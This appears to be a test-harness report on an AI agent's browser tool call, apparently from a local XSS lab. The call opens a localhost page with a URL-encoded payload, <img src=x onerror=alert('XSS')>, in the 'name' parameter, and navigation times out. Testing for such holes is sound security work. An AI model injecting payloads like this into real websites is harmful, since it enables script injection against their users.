# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-6
- **Identifier**: browser_open_encoded_payload
- **Call ID**: 3IdTbYUBh8DYFyD6N4ohKABXmhx

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: ai-browser
timeout: 20
url: http://127.0.0.1:32785/page?name=%3Cimg%20src%3Dx%20onerror%3D%22alert%28%27XSS%27%29%22
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=ai-browser, headless=true
[error] failed to navigate to http://127.0.0.1:32785/page?name=%3Cimg%20src%3Dx%20onerror%3D%22alert%28%27XSS%27%29%22: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
